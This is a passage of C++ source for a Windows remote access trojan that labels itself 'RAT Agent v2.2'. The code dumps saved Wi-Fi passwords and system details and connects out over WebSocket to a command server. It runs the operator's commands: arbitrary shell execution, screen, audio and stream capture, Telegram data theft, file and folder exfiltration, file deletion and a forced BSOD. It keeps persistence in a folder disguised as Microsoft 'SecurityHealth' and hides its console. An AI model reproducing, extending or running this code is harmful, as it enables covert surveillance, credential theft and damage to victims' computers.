        std::string report = "=== STEALER REPORT ===\n";
        
        auto now = std::chrono::system_clock::now();
        auto time = std::chrono::system_clock::to_time_t(now);
        std::tm tm_buf;
        localtime_s(&tm_buf, &time);
        std::ostringstream oss;
        oss << std::put_time(&tm_buf, "%Y-%m-%d %H:%M:%S");
        report += "Time: " + oss.str() + "\n\n";
        
        report += steal_wifi();
        report += steal_sysinfo();
        
        log("[+] Stealer done");
        return report;
    }
    
private:
    std::string steal_wifi() {
        std::string result = "=== WIFI ===\n";
        std::string output = exec_command("netsh wlan show profiles");
        
        std::regex profile_regex("All User Profile\\s*:\\s*(.+)");
        std::smatch match;
        std::string::const_iterator searchStart(output.cbegin());
        
        while (std::regex_search(searchStart, output.cend(), match, profile_regex)) {
            std::string profile = match[1].str();
            // Trim
            profile.erase(0, profile.find_first_not_of(" \t\r\n"));
            profile.erase(profile.find_last_not_of(" \t\r\n") + 1);
            
            std::string pwd_output = exec_command("netsh wlan show profile \"" + profile + "\" key=clear");
            std::regex key_regex("Key Content\\s*:\\s*(.+)");
            std::smatch key_match;
            
            if (std::regex_search(pwd_output, key_match, key_regex)) {
                result += profile + ": " + key_match[1].str() + "\n";
            } else {
                result += profile + ": N/A\n";
            }
            searchStart = match.suffix().first;
        }
        return result + "\n";
    }
    
    std::string steal_sysinfo() {
        char hostname[256], username[UNLEN + 1];
        DWORD size = UNLEN + 1;
        gethostname(hostname, sizeof(hostname));
        GetUserNameA(username, &size);
        
        return std::string("=== SYSTEM ===\n") +
               "PC: " + hostname + "\n" +
               "User: " + username + "\n";
    }
};

// ============== Agent ==============

class Agent {
    std::string pc_id;
    std::string cwd;
    RTMPStreamer streamer;
    VideoRecorder recorder;
    Stealer stealer;
    AudioRecorder audio_recorder;
    TelegramStealer telegram_stealer;
    Screamer screamer;
    SOCKET sock = INVALID_SOCKET;
    std::mutex ws_mutex; // Protect socket
    std::mutex cwd_mutex; // Protect cwd
    
public:
    std::string get_cwd() {
        std::lock_guard<std::mutex> lock(cwd_mutex);
        return cwd;
    }
    
    void set_cwd(const std::string& path) {
        std::lock_guard<std::mutex> lock(cwd_mutex);
        cwd = path;
    }
    Agent() {
        pc_id = get_pc_id();
        // Initialize cwd as UTF-8 from Wide string
        wchar_t* user_profile = _wgetenv(L"USERPROFILE");
        if (user_profile) {
            cwd = wstring_to_string(user_profile);
        } else {
            cwd = "C:\\";
        }
        log("[*] Agent: " + pc_id);
    }
    JSON get_info() {
        JSON info = JSON::object();
        
        char hostname[256];
        gethostname(hostname, sizeof(hostname));
        info["hostname"] = ansi_to_utf8(hostname);
        
        char ip[64] = "?";
        hostent* host = gethostbyname(hostname);
        if (host) inet_ntop(AF_INET, host->h_addr_list[0], ip, sizeof(ip));
        info["ip"] = ip;
        
        SYSTEM_INFO si;
        GetSystemInfo(&si);
        info["cpu_info"] = std::to_string(si.dwNumberOfProcessors) + " cores";
        
        MEMORYSTATUSEX mem = {sizeof(MEMORYSTATUSEX)};
        GlobalMemoryStatusEx(&mem);
        info["ram_total"] = std::to_string(mem.ullTotalPhys / (1024 * 1024 * 1024)) + " GB";
        
        info["os_info"] = "Windows";
        info["gpu_info"] = "?";
        
        return info;
    }

    JSON cmd_change_dir(const JSON& p) {
        std::string path_str = p.get_string("path");
        log("[CMD] change_dir: " + path_str);
        
        fs::path new_path;
        
        if (path_str == "..") {
             // Go up
             fs::path current = get_fs_path(get_cwd()); // Safe access
             new_path = current.parent_path();
        } else {
             new_path = get_fs_path(path_str);
        }
        
        try {
            if (fs::exists(new_path) && fs::is_directory(new_path)) {
                // Store cwd as UTF-8 using our helper
                set_cwd(wstring_to_string(fs::absolute(new_path).wstring()));
                return cmd_list_dir();
            }
        } catch (...) {}
        
        JSON r = JSON::object();
        r["error"] = "Path not found";
        return r;
    }

    JSON handle(const JSON& data) {
        std::string cmd = data.get_string("command");
        JSON params = data.has("params") ? data.obj.at("params") : JSON::object();
        
        log("[CMD] Executing: " + cmd);
        
        try {
            // Command handlers
            if (cmd == "screenshot") return cmd_screenshot(params);
            if (cmd == "start_screen_stream") return streamer.start_screen(params.get_string("stream_key"), params.get_string("platform", "twitch"));
            if (cmd == "stop_all") return streamer.stop();
            if (cmd == "record_screen") return recorder.record_screen(params.get_int("duration", 10));
            if (cmd == "record_audio") return audio_recorder.record(params.get_int("duration", 10));
            if (cmd == "stealer") { JSON r = JSON::object(); r["data"] = stealer.run(); return r; }
            if (cmd == "steal_telegram") return telegram_stealer.steal();
            if (cmd == "screamer") return screamer.run(params.get_string("image"), params.get_string("sound"), params.get_int("duration", 5), params.get_string("record_mode", "none"));
            if (cmd == "show_notification") return FakeNotification::show(params.get_string("app_name"), params.get_string("title"), params.get_string("message"));
            if (cmd == "lock") return cmd_lock();
            if (cmd == "shutdown") return cmd_shutdown();
            if (cmd == "restart") return cmd_restart();
            if (cmd == "bsod") return cmd_bsod();
            if (cmd == "execute_cmd") return cmd_execute(params);
            if (cmd == "list_dir") return cmd_list_dir();
            if (cmd == "change_dir") return cmd_change_dir(params);
            if (cmd == "download_file") return cmd_download_file(params);
            if (cmd == "processes") return cmd_processes();
            if (cmd == "clipboard_get") return cmd_clipboard_get();
            if (cmd == "clipboard_set") return cmd_clipboard_set(params);
            if (cmd == "show_message") return cmd_show_message(params);
            if (cmd == "fake_telegram") return cmd_fake_telegram(params);
            if (cmd == "selfdestruct") { remove_persistence(); exit(0); }
            if (cmd == "uninstall") { JSON r = JSON::object(); r["status"] = remove_persistence() ? "OK" : "Failed"; return r; }
            if (cmd == "reinstall") { JSON r = JSON::object(); r["status"] = install_persistence() ? "OK" : "Failed"; return r; }
            if (cmd == "vol_max") return cmd_vol_max();
            if (cmd == "vol_min") return cmd_vol_min();
            if (cmd == "full_report") return cmd_full_report();
            if (cmd == "install_ffmpeg") return FFmpegManager::install();
            if (cmd == "get_quality") return cmd_get_quality();
            if (cmd == "set_stream_quality") return cmd_set_stream_quality(params);
            if (cmd == "set_record_quality") return cmd_set_record_quality(params);
            if (cmd == "minimize") return cmd_minimize();
            if (cmd == "open_url") return cmd_open_url(params);
            if (cmd == "rename_file") return cmd_rename_file(params);
            if (cmd == "delete_file") return cmd_delete_file(params);
            if (cmd == "kill_process") return cmd_kill_process(params);
            if (cmd == "archive_folder") return cmd_archive_folder(params);
            
            JSON r = JSON::object();
            r["error"] = "Unknown command: " + cmd;
            log("[CMD] Unknown: " + cmd);
            return r;

        } catch (const std::exception& e) {
            log("[!] Exception in command " + cmd + ": " + e.what());
            JSON r = JSON::object();
            r["error"] = std::string("Exception: ") + e.what();
            return r;
        } catch (...) {
            log("[!] Unknown exception in command " + cmd);
            JSON r = JSON::object();
            r["error"] = "Critical error during execution";
            return r;
        }
    }

    void process_command(JSON data) {
        std::string type = data.get_string("type");
        std::string cmd = data.get_string("command");
        std::string id = data.get_string("id");
        
        // Ignore noise (status messages without command)
        if (type == "status" || (type.empty() && cmd.empty())) return;
        
        // Set up callback or just capture result
        JSON result = handle(data);
        
        JSON resp = JSON::object();
        resp["type"] = "response";
        resp["id"] = id;
        resp["result"] = result;
        
        std::string resp_str = resp.dump();
        
        {
             std::lock_guard<std::mutex> lock(ws_mutex);
             if (sock != INVALID_SOCKET) {
                 log("[>] Sending response (" + std::to_string(resp_str.size()) + " bytes) for " + cmd);
             }
        }
        ws_send(resp_str);
    }
    
private:
    JSON cmd_screenshot(const JSON&) {
        auto data = capture_screenshot();
        if (!data.empty()) {
            JSON r = JSON::object();
            r["data"] = base64_encode(data);
            return r;
        }
        JSON r = JSON::object();
        r["error"] = "Screenshot failed";
        return r;
    }
    
    JSON cmd_lock() { LockWorkStation(); JSON r = JSON::object(); r["status"] = "Locked"; return r; }
    JSON cmd_shutdown() { exec_command("shutdown /s /t 0"); JSON r = JSON::object(); r["status"] = "Shutdown"; return r; }
    JSON cmd_restart() { exec_command("shutdown /r /t 0"); JSON r = JSON::object(); r["status"] = "Restart"; return r; }
    
    JSON cmd_bsod() {
        typedef NTSTATUS(NTAPI* pRtlAdjustPrivilege)(ULONG, BOOLEAN, BOOLEAN, PBOOLEAN);
        typedef NTSTATUS(NTAPI* pNtRaiseHardError)(NTSTATUS, ULONG, ULONG, PULONG_PTR, ULONG, PULONG);
        
        HMODULE ntdll = GetModuleHandleA("ntdll.dll");
        if (ntdll) {
            auto RtlAdjustPrivilege = (pRtlAdjustPrivilege)GetProcAddress(ntdll, "RtlAdjustPrivilege");
            auto NtRaiseHardError = (pNtRaiseHardError)GetProcAddress(ntdll, "NtRaiseHardError");
            
            if (RtlAdjustPrivilege && NtRaiseHardError) {
                BOOLEAN enabled;
                ULONG response;
                RtlAdjustPrivilege(19, TRUE, FALSE, &enabled);
                NtRaiseHardError(0xC0000022, 0, 0, nullptr, 6, &response);
            }
        }
        JSON r = JSON::object();
        r["status"] = "BSOD";
        return r;
    }
    
    JSON cmd_execute(const JSON& p) {
        std::string output = exec_command(p.get_string("cmd"));
        JSON r = JSON::object();
        r["output"] = output.empty() ? "OK" : output;
        return r;
    }
    
    JSON cmd_list_dir() {
        std::string current = get_cwd(); // Safe copy
        JSON r = JSON::object();
        r["path"] = current;
        std::string files;
        try {
            for (const auto& entry : fs::directory_iterator(current)) {
                std::string name = wstring_to_string(entry.path().filename().wstring());
                if (entry.is_directory()) files += "[DIR] " + name + "\n";
                else files += "[FILE] " + name + "\n";
            }
        } catch (const std::exception& e) {
            files = std::string("Error: ") + e.what();
        } catch (...) {
            files = "Error accessing directory";
        }
        r["files"] = files;
        return r;
    }
    

    

    
    JSON cmd_minimize() {
        // Simulate Win+D to minimize all windows (show desktop)
        INPUT inputs[4] = {};
        
        // Press Win
        inputs[0].type = INPUT_KEYBOARD;
        inputs[0].ki.wVk = VK_LWIN;
        
        // Press D
        inputs[1].type = INPUT_KEYBOARD;
        inputs[1].ki.wVk = 'D';
        
        // Release D
        inputs[2].type = INPUT_KEYBOARD;
        inputs[2].ki.wVk = 'D';
        inputs[2].ki.dwFlags = KEYEVENTF_KEYUP;
        
        // Release Win
        inputs[3].type = INPUT_KEYBOARD;
        inputs[3].ki.wVk = VK_LWIN;
        inputs[3].ki.dwFlags = KEYEVENTF_KEYUP;
        
        SendInput(4, inputs, sizeof(INPUT));
        
        JSON r = JSON::object();
        r["status"] = "All windows minimized";
        return r;
    }

    JSON cmd_open_url(const JSON& p) {
        std::string url = p.get_string("url");
        if (url.empty()) {
            JSON r = JSON::object();
            r["error"] = "URL is empty";
            return r;
        }
        ShellExecuteA(nullptr, "open", url.c_str(), nullptr, nullptr, SW_SHOWNORMAL);
        JSON r = JSON::object();
        r["status"] = "Opened: " + url;
        return r;
    }

    // Helper to properly handle paths with Unicode on Windows
    fs::path get_fs_path(const std::string& path_utf8) {
        // Log raw path for debugging
        log("[PATH] Raw input: " + path_utf8);
        
        fs::path p;
        try {
            // Convert UTF-8 to wide string for fs::path
            std::wstring wpath = string_to_wstring(path_utf8);
            p = fs::path(wpath);
            
            // If relative, join with cwd
            if (p.is_relative()) {
                 fs::path current(string_to_wstring(get_cwd())); // Safe access
                 p = current / p;
            }
            log("[PATH] Resolved: " + p.string());
        } catch (const std::exception& e) {
            log("[PATH] Error resolving path: " + std::string(e.what()));
        }
        return p;
    }

    JSON cmd_download_file(const JSON& p) {
        std::string path_str = p.get_string("path");
        log("[CMD] download_file: " + path_str);
        
        fs::path path = get_fs_path(path_str);
        
        if (fs::exists(path) && fs::is_regular_file(path)) {
            try {
                std::ifstream file(path, std::ios::binary);
                if (!file.is_open()) {
                     JSON r = JSON::object();
                     r["error"] = "Cannot open file (locked or permission denied)";
                     return r;
                }
                std::vector<unsigned char> data((std::istreambuf_iterator<char>(file)), {});
                
                JSON r = JSON::object();
                r["data"] = base64_encode(data);
                r["filename"] = path.filename().string();
                log("[CMD] File downloaded: " + path.string() + " (" + std::to_string(data.size()) + " bytes)");
                return r;
            } catch (const std::exception& e) {
                 JSON r = JSON::object();
                 r["error"] = std::string("Read error: ") + e.what();
                 return r;
            }
        }
        
        log("[CMD] File not found or not regular file: " + path.string());
        JSON r = JSON::object();
        r["error"] = "Not found: " + path.string();
        return r;
    }

    JSON cmd_rename_file(const JSON& p) {
        std::string old_str = p.get_string("old_path");
        std::string new_str = p.get_string("new_path");
        
        fs::path old_path = get_fs_path(old_str);
        fs::path new_path = get_fs_path(new_str);
        
        try {
            fs::rename(old_path, new_path);
            JSON r = JSON::object();
            r["status"] = "Renamed";
            return r;
        } catch (const std::exception& e) {
            JSON r = JSON::object();
            r["error"] = e.what();
            return r;
        }
    }

    JSON cmd_delete_file(const JSON& p) {
        fs::path path = get_fs_path(p.get_string("path"));
        
        try {
            if (fs::exists(path)) {
                if (fs::is_directory(path)) {
                    fs::remove_all(path);
                } else {
                    fs::remove(path);
                }
                JSON r = JSON::object();
                r["status"] = "Deleted";
                return r;
            }
            JSON r = JSON::object();
            r["error"] = "Path not found";
            return r;
        } catch (const std::exception& e) {
            JSON r = JSON::object();
            r["error"] = e.what();
            return r;
        }
    }

    JSON cmd_archive_folder(const JSON& p) {
        std::string path_str = p.get_string("path"); // Original UTF-8 string
        fs::path path = get_fs_path(path_str);
        
        if (!fs::exists(path)) {
            log("[CMD] Archive error: Path does not exist: " + path.string());
            JSON r = JSON::object();
            r["error"] = "Path not found";
            return r;
        }
        
        if (!fs::is_directory(path)) {
            log("[CMD] Archive error: Path is not a directory: " + path.string());
            JSON r = JSON::object();
            r["error"] = "Not a directory";
            return r;
        }
        
        // Use UUID for temp file to avoid collisions
        std::string uuid = generate_uuid();
        
        // Use fs::temp_directory_path for reliable temp dir
        fs::path temp_dir;
        try {
            temp_dir = fs::temp_directory_path();
        } catch (...) {
            temp_dir = fs::path(std::getenv("TEMP"));
        }

        fs::path zip_path = temp_dir / (uuid + ".zip");
        fs::path script_path = temp_dir / (uuid + ".ps1");
        
        // Convert absolute paths into UTF-8 strings for the script content
        std::string target_path_utf8 = wstring_to_string(fs::absolute(path).wstring());
        std::string zip_path_utf8 = wstring_to_string(fs::absolute(zip_path).wstring());
        
        // Escape quotes helper (lamda-like or inline)
        auto escape = [](std::string s) {
            size_t pos = 0;
            while ((pos = s.find("'", pos)) != std::string::npos) {
                s.replace(pos, 1, "''");
                pos += 2;
            }
            return s;
        };
        
        std::string script = 
            "$ProgressPreference = 'SilentlyContinue'; "
            "Compress-Archive -Path '" + escape(target_path_utf8) + "\\*' -DestinationPath '" + escape(zip_path_utf8) + "' -Force";
            
        // Write script to file with UTF-8 BOM
        try {
            std::ofstream script_file(script_path, std::ios::binary);
            script_file << "\xEF\xBB\xBF"; // UTF-8 BOM
            script_file << script;
            script_file.close();
        } catch (...) {
             JSON r = JSON::object();
             r["error"] = "Failed to write temp script";
             return r;
        }
        
        // Execute PowerShell script
        // We use the string() method which returns native path (ANSI) for the command line.
        // This is safe assuming the TEMP path (UUID) doesn't contain crazy characters.
        exec_command("powershell.exe -ExecutionPolicy Bypass -File \"" + script_path.string() + "\"");
        
        // Cleanup script
        try { fs::remove(script_path); } catch(...) {}
        
        if (fs::exists(zip_path)) {
            try {
                std::ifstream file(zip_path, std::ios::binary);
                std::vector<unsigned char> data((std::istreambuf_iterator<char>(file)), {});
                file.close();
                
                JSON r = JSON::object();
                r["data"] = base64_encode(data);
                r["filename"] = path.filename().string() + ".zip";
                
                fs::remove(zip_path);
                return r;
            } catch (...) {}
        }
        
        JSON r = JSON::object();
        r["error"] = "Archive failed";
        return r;
    }

    JSON cmd_processes() {
        JSON list = JSON::array();
        HANDLE snapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
        if (snapshot != INVALID_HANDLE_VALUE) {
            PROCESSENTRY32W pe = {sizeof(PROCESSENTRY32W)};
            if (Process32FirstW(snapshot, &pe)) {
                do {
                    JSON proc = JSON::object();
                    proc["pid"] = (int)pe.th32ProcessID;
                    proc["name"] = wstring_to_string(pe.szExeFile);
                    list.arr.push_back(proc);
                } while (Process32NextW(snapshot, &pe));
            }
            CloseHandle(snapshot);
        }
        JSON r = JSON::object();
        r["processes"] = list;
        return r;
    }

    JSON cmd_kill_process(const JSON& p) {
        int pid = p.get_int("pid");
        HANDLE hProcess = OpenProcess(PROCESS_TERMINATE, FALSE, pid);
        if (hProcess == NULL) {
             JSON r = JSON::object();
             r["error"] = "Failed to open process";
             return r;
        }
        if (TerminateProcess(hProcess, 0)) {
             CloseHandle(hProcess);
             JSON r = JSON::object();
             r["status"] = "Process terminated";
             return r;
        }
        CloseHandle(hProcess);
        JSON r = JSON::object();
        r["error"] = "Failed to terminate process";
        return r;
    }

    JSON cmd_clipboard_get() {
        JSON r = JSON::object();
        r["text"] = ""; 
        
        if (!IsClipboardFormatAvailable(CF_UNICODETEXT)) return r;
        
        if (OpenClipboard(nullptr)) {
            HANDLE h = GetClipboardData(CF_UNICODETEXT);
            if (h) {
                wchar_t* wtext = (wchar_t*)GlobalLock(h);
                if (wtext) {
                    // Safety: use GlobalSize to prevent reading beyond buffer if not null-terminated
                    size_t size = GlobalSize(h) / sizeof(wchar_t);
                    if (size > 0) {
                        // Ensure we don't read past buffer, find actual length
                        size_t len = 0;
                        while (len < size && wtext[len] != 0) len++;
                        std::wstring ws(wtext, len);
                        r["text"] = wstring_to_string(ws);
                    }
                    GlobalUnlock(h);
                }
            }
            CloseClipboard();
        }
        return r;
    }
    
    JSON cmd_clipboard_set(const JSON& p) {
        std::string text = p.get_string("text");
        std::wstring wtext = string_to_wstring(text);
        if (OpenClipboard(nullptr)) {
            EmptyClipboard();
            HGLOBAL h = GlobalAlloc(GMEM_MOVEABLE, (wtext.size() + 1) * sizeof(wchar_t));
            if (h) {
                wchar_t* dst = (wchar_t*)GlobalLock(h);
                memcpy(dst, wtext.c_str(), (wtext.size() + 1) * sizeof(wchar_t));
                GlobalUnlock(h);
                SetClipboardData(CF_UNICODETEXT, h);
            }
            CloseClipboard();
        }
        JSON r = JSON::object();
        r["status"] = "OK";
        return r;
    }
    
    JSON cmd_show_message(const JSON& p) {
        std::string text = p.get_string("text");
        std::string title = p.get_string("title", "Message");
        std::thread([=]() { MessageBoxA(nullptr, text.c_str(), title.c_str(), MB_OK | MB_ICONINFORMATION); }).detach();
        JSON r = JSON::object();
        r["status"] = "OK";
        return r;
    }

    JSON cmd_fake_telegram(const JSON& p) {
        // Use FakeNotification to show a realistic toast instead of a message box
        // mimicking the logic from agent.py (sender/message)
        std::string sender = p.get_string("sender", "Telegram");
        std::string msg = p.get_string("message", "You have a new message");
        
        return FakeNotification::show("Telegram Desktop", sender, msg);
    }
    
    JSON cmd_vol_max() {
        CoInitialize(nullptr);
        IMMDeviceEnumerator* enumerator = nullptr;
        CoCreateInstance(__uuidof(MMDeviceEnumerator), nullptr, CLSCTX_ALL, __uuidof(IMMDeviceEnumerator), (void**)&enumerator);
        if (enumerator) {
            IMMDevice* device = nullptr;
            enumerator->GetDefaultAudioEndpoint(eRender, eConsole, &device);
            if (device) {
                IAudioEndpointVolume* volume = nullptr;
                device->Activate(__uuidof(IAudioEndpointVolume), CLSCTX_ALL, nullptr, (void**)&volume);
                if (volume) { volume->SetMasterVolumeLevelScalar(1.0f, nullptr); volume->Release(); }
                device->Release();
            }
            enumerator->Release();
        }
        CoUninitialize();
        JSON r = JSON::object();
        r["status"] = "Volume: 100%";
        return r;
    }
    
    JSON cmd_vol_min() {
        CoInitialize(nullptr);
        IMMDeviceEnumerator* enumerator = nullptr;
        CoCreateInstance(__uuidof(MMDeviceEnumerator), nullptr, CLSCTX_ALL, __uuidof(IMMDeviceEnumerator), (void**)&enumerator);
        if (enumerator) {
            IMMDevice* device = nullptr;
            enumerator->GetDefaultAudioEndpoint(eRender, eConsole, &device);
            if (device) {
                IAudioEndpointVolume* volume = nullptr;
                device->Activate(__uuidof(IAudioEndpointVolume), CLSCTX_ALL, nullptr, (void**)&volume);
                if (volume) { volume->SetMasterVolumeLevelScalar(0.0f, nullptr); volume->Release(); }
                device->Release();
            }
            enumerator->Release();
        }
        CoUninitialize();
        JSON r = JSON::object();
        r["status"] = "Volume: 0%";
        return r;
    }
    
    JSON cmd_full_report() {
        MEMORYSTATUSEX mem = {sizeof(MEMORYSTATUSEX)};
        GlobalMemoryStatusEx(&mem);
        
        SYSTEM_INFO si;
        GetSystemInfo(&si);
        
        std::ostringstream oss;
        oss << "CPU: " << si.dwNumberOfProcessors << " cores\n";
        oss << "RAM: " << (mem.ullTotalPhys - mem.ullAvailPhys) / (1024*1024*1024) << "/" 
            << mem.ullTotalPhys / (1024*1024*1024) << "GB (" << mem.dwMemoryLoad << "%)\n";
        
        JSON r = JSON::object();
        r["report"] = oss.str();
        return r;
    }
    
    JSON cmd_get_quality() {
        auto sq = STREAM_PRESETS[current_stream_quality];
        auto rq = RECORD_PRESETS[current_record_quality];
        JSON r = JSON::object();
        r["stream"] = current_stream_quality + " (" + sq.resolution + "@" + std::to_string(sq.fps) + "fps, " + sq.bitrate + ")";
        r["record"] = current_record_quality + " (" + rq.resolution + "@" + std::to_string(rq.fps) + "fps)";
        return r;
    }
    
    JSON cmd_set_stream_quality(const JSON& p) {
        std::string q = p.get_string("quality", "720p30");
        if (STREAM_PRESETS.find(q) != STREAM_PRESETS.end()) {
            current_stream_quality = q;
            auto preset = STREAM_PRESETS[q];
            JSON r = JSON::object();
            r["status"] = "Stream: " + q;
            r["resolution"] = preset.resolution;
            r["fps"] = preset.fps;
            r["bitrate"] = preset.bitrate;
            return r;
        }
        JSON r = JSON::object();
        r["error"] = "Unknown: " + q;
        return r;
    }
    
    JSON cmd_set_record_quality(const JSON& p) {
        std::string q = p.get_string("quality", "medium");
        if (RECORD_PRESETS.find(q) != RECORD_PRESETS.end()) {
            current_record_quality = q;
            auto preset = RECORD_PRESETS[q];
            JSON r = JSON::object();
            r["status"] = "Record: " + q;
            r["resolution"] = preset.resolution;
            r["fps"] = preset.fps;
            return r;
        }
        JSON r = JSON::object();
        r["error"] = "Unknown: " + q;
        return r;
    }
    
public:
    void run() {
        WSADATA wsaData;
        WSAStartup(MAKEWORD(2, 2), &wsaData);
        
        while (true) {
            try {
                log("[*] Connecting to " + WS_HOST + ":" + std::to_string(WS_PORT) + "...");
                
                sock = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
                if (sock == INVALID_SOCKET) throw std::runtime_error("Socket creation failed");
                
                sockaddr_in server = {};
                server.sin_family = AF_INET;
                server.sin_port = htons(WS_PORT);
                inet_pton(AF_INET, WS_HOST.c_str(), &server.sin_addr);
                
                if (connect(sock, (sockaddr*)&server, sizeof(server)) == SOCKET_ERROR) {
                    throw std::runtime_error("Connection failed");
                }
                
                // WebSocket handshake
                // Key must be 16 bytes base64 encoded
                std::vector<unsigned char> nonce(16);
                for(int i=0; i<16; i++) nonce[i] = rand() % 256;
                std::string key = base64_encode(nonce);
                std::string handshake = 
                    "GET / HTTP/1.1\r\n"
                    "Host: " + WS_HOST + ":" + std::to_string(WS_PORT) + "\r\n"
                    "Upgrade: websocket\r\n"
                    "Connection: Upgrade\r\n"
                    "Sec-WebSocket-Key: " + key + "\r\n"
                    "Sec-WebSocket-Version: 13\r\n\r\n";
                
                send(sock, handshake.c_str(), handshake.length(), 0);
                
                char response[4096];
                recv(sock, response, sizeof(response), 0);
                
                if (std::string(response).find("101") == std::string::npos) {
                    throw std::runtime_error("WebSocket handshake failed");
                }
                
                log("[+] Connected!");
                
                // Register
                JSON reg = JSON::object();
                reg["type"] = "register";
                reg["pc_id"] = pc_id;
                reg["info"] = get_info();
                ws_send(reg.dump());
                
                // Main loop
                while (true) {
                    std::string msg = ws_recv();
                    if (msg.empty()) {
                        log("[-] Empty message received, breaking loop");
                        break;
                    }
                    
                    log("[<] Received: " + msg.substr(0, 200)); // Log first 200 chars
                    
                    JSON data = JSON::parse(msg);
                    std::string type = data.get_string("type");
                    
                    log("[*] Message type: '" + type + "'");
                    
                    if (type == "ping") {
                        JSON pong = JSON::object();
                        pong["type"] = "pong";
                        ws_send(pong.dump());
                        log("[>] Sent pong");
                        continue;
                    }
                    
                    if (type == "need_register") {
                        JSON reg2 = JSON::object();
                        reg2["type"] = "register";
                        reg2["pc_id"] = pc_id;
                        reg2["info"] = get_info();
                        ws_send(reg2.dump());
                        log("[>] Sent re-register");
                        continue;
                    }

                    // Process command asynchronously
                    std::thread(&Agent::process_command, this, data).detach();
                }
                
            } catch (const std::exception& e) {
                log(std::string("[-] Error: ") + e.what());
            }
            
            if (sock != INVALID_SOCKET) { closesocket(sock); sock = INVALID_SOCKET; }
            log("[*] Reconnecting in " + std::to_string(RECONNECT_DELAY) + "s...");
            Sleep(RECONNECT_DELAY * 1000);
        }
        
        WSACleanup();
    }
    
private:
    void ws_send(const std::string& msg, int opcode = 0x1) {
        std::vector<unsigned char> frame;
        frame.push_back(0x80 | (opcode & 0x0F)); // FIN + Opcode as integer
        
        if (msg.size() < 126) {
            frame.push_back(0x80 | msg.size()); // Masked
        } else if (msg.size() < 65536) {
            frame.push_back(0x80 | 126);
            frame.push_back((msg.size() >> 8) & 0xFF);
            frame.push_back(msg.size() & 0xFF);
        } else {
            frame.push_back(0x80 | 127);
            for (int i = 7; i >= 0; i--) frame.push_back((msg.size() >> (i * 8)) & 0xFF);
        }
        
        // Masking key
        unsigned char mask[4] = {0x12, 0x34, 0x56, 0x78};
        for (int i = 0; i < 4; i++) frame.push_back(mask[i]);
        
        // Masked payload
        for (size_t i = 0; i < msg.size(); i++) {
            frame.push_back(msg[i] ^ mask[i % 4]);
        }
        
        std::lock_guard<std::mutex> lock(ws_mutex);
        if (sock == INVALID_SOCKET) return; 
        send(sock, (char*)frame.data(), frame.size(), 0);
    }
    
    std::string ws_recv() {
        while (true) {
            unsigned char header[2];
            int r = recv(sock, (char*)header, 2, 0);
            if (r != 2) return "";
            
            int opcode = header[0] & 0x0F;
            bool masked = header[1] & 0x80;
            size_t len = header[1] & 0x7F;
            
            if (len == 126) {
                unsigned char ext[2];
                recv(sock, (char*)ext, 2, 0);
                len = (ext[0] << 8) | ext[1];
            } else if (len == 127) {
                unsigned char ext[8];
                recv(sock, (char*)ext, 8, 0);
                // Simple 64-bit length handling (using lower 32 bits effectively for size_t on 32bit or just cast)
                // Assuming size_t is enough
                size_t len64 = 0;
                for (int i = 0; i < 8; i++) len64 = (len64 << 8) | ext[i];
                len = (size_t)len64; 
            }
            
            unsigned char mask[4] = {0};
            if (masked) recv(sock, (char*)mask, 4, 0);
            
            std::string payload;
            if (len > 0) {
                payload.resize(len);
                size_t received = 0;
                while (received < len) {
                    int r = recv(sock, &payload[received], len - received, 0);
                    if (r <= 0) return "";
                    received += r;
                }
                
                if (masked) {
                    for (size_t i = 0; i < len; i++) payload[i] ^= mask[i % 4];
                }
            }
            
            if (opcode == 0x9) { // PING
                ws_send(payload, 0xA); // PONG
                continue;
            }
            if (opcode == 0x8) return ""; // CLOSE
            if (opcode == 0x1) return payload; // TEXT
            
            // Ignore others
            continue;
        }
    }
};

// ============== Main ==============

int main() {
    // Init paths
    char appdata[MAX_PATH], localappdata[MAX_PATH];
    SHGetFolderPathA(nullptr, CSIDL_APPDATA, nullptr, 0, appdata);
    SHGetFolderPathA(nullptr, CSIDL_LOCAL_APPDATA, nullptr, 0, localappdata);
    
    APPDATA = appdata;
    LOCALAPPDATA = localappdata;
    PERSISTENCE_FOLDER = APPDATA + "\\Microsoft\\Windows\\SecurityHealth";
    FFMPEG_FOLDER = APPDATA + "\\Microsoft\\Windows\\FFmpeg";
    FFMPEG_PATH = FFMPEG_FOLDER + "\\ffmpeg.exe";
    
    log("==================================================");
    log("  RAT Agent v2.2 (C++)");
    log("==================================================");
    
#ifdef RELEASE_BUILD
    // Hide console in release mode
    HWND console = GetConsoleWindow();
    if (console) {
        ShowWindow(console, SW_HIDE);
    }
#endif
    
    // Init GDI+
    Gdiplus::GdiplusStartupInput gdiplusStartupInput;
    Gdiplus::GdiplusStartup(&gdiplusToken, &gdiplusStartupInput, nullptr);

    Agent agent;
    agent.run();
    
    Gdiplus::GdiplusShutdown(gdiplusToken);
    
    return 0;
}
